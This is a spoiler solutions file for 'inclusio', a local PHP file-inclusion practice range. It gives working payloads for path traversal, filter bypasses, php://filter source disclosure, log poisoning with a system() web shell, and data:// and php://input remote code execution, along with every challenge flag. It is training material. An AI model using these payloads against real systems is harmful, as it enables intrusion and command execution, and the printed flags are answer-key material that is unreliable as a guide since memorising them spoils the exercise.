# Solutions — inclusio (File Inclusion range)

Spoilers. Try the challenges first — each has a **Hints** button in-page if you get stuck.
Base URL assumes `http://127.0.0.1:8001`. Flags are neutral on purpose (they don't reveal the technique).

| # | Challenge | Param | Technique | Flag |
|---|-----------|-------|-----------|------|
| 1 | Page Loader      | `page`     | Absolute path (filter only bans `..`)      | `FLAG{inclusio_a3f90c17}` |
| 2 | File Download    | `file`     | Null-byte suffix bypass (legacy, emulated) | `FLAG{inclusio_7c21b8e4}` |
| 3 | Localization     | `locale`   | Nested `....//` (non-recursive strip)      | `FLAG{inclusio_1f6d4a90}` |
| 4 | Document Viewer  | `doc`      | Double URL encoding                        | `FLAG{inclusio_9b03e7c5}` |
| 5 | Template Gallery | `template` | `php://filter` source disclosure           | `FLAG{inclusio_4e8a2f61}` |
| 6 | Audit Log        | `view`     | LFI → read the access log                  | `FLAG{inclusio_c05d9342}` |
| 7 | Plugin Loader    | `module`   | LFI → RCE via log poisoning                | `FLAG{inclusio_6a1e7b88}` |
| 8 | Theme Proxy      | `src`      | RFI / `data://` wrapper → RCE              | `FLAG{inclusio_2d94f0a3}` |

Submit each flag in the page (or the bar on the landing) — progress is tracked in a cookie.

---

## 1 · Page Loader — absolute path
Relative names load from `pages/`; the filter only bans `..`. An absolute path has no base folder to escape.
```
/load/?page=/flags/load.flag
/load/?page=/etc/passwd
```

## 2 · File Download — null byte
`readfile("pages/".$_GET['file'].".php")`. Cut the appended `.php` with a null byte (emulated legacy behaviour).
```
/download/?file=../../../../flags/download.flag%00
```

## 3 · Localization — nested `....//`
`str_replace('../','',$locale)` runs once. `....//` → `../` after one pass.
```
/lang/?locale=....//....//....//....//flags/lang.flag
```

## 4 · Document Viewer — double URL encoding
The check sees the once-decoded value, then the app `urldecode()`s again. Encode `../` twice.
```
/docs/?doc=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fflags%252fdocs.flag
```

## 5 · Template Gallery — php://filter
`include()` executes the file, so reading `config.php` runs it and prints nothing. Read the source as base64.
```
/render/?template=php://filter/convert.base64-encode/resource=config.php
# then: echo '<base64>' | base64 -d   → the flag is the 'flag' value
```

## 6 · Audit Log — read the access log
Full traversal, read-only. A login token was logged. Read this feature's seeded Apache log.
```
/audit/?view=../../../log/apache2/audit.log
```

## 7 · Plugin Loader — log poisoning → RCE
Wrappers are blocked, so poison a real file. The User-Agent lands in the access log; include it. Use **single quotes** inside the payload (combined log format escapes double quotes). The flag is in the process env.
```bash
# 1) poison
curl -s -A '<?php system($_GET['"'"'c'"'"']); ?>' http://127.0.0.1:8001/plugins/
# 2) include + run
curl -s 'http://127.0.0.1:8001/plugins/?module=/var/log/apache2/access.log&c=echo%20$RCE_FLAG'
# any command: &c=id , &c=whoami
```

## 8 · Theme Proxy — RFI / wrapper → RCE
`allow_url_include = On`. Carry PHP inline with `data://` — no hosting needed. The flag is in the process env.
```bash
# <?php system($_GET["c"]); ?>  base64 = PD9waHAgc3lzdGVtKCRfR0VUWyJjIl0pOyA/Pg==
curl -s 'http://127.0.0.1:8001/theme/?src=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjIl0pOyA/Pg==&c=echo%20$RFI_FLAG'

# php://input variant:
curl -s 'http://127.0.0.1:8001/theme/?src=php://input&c=id' --data '<?php system($_GET["c"]); ?>'
```
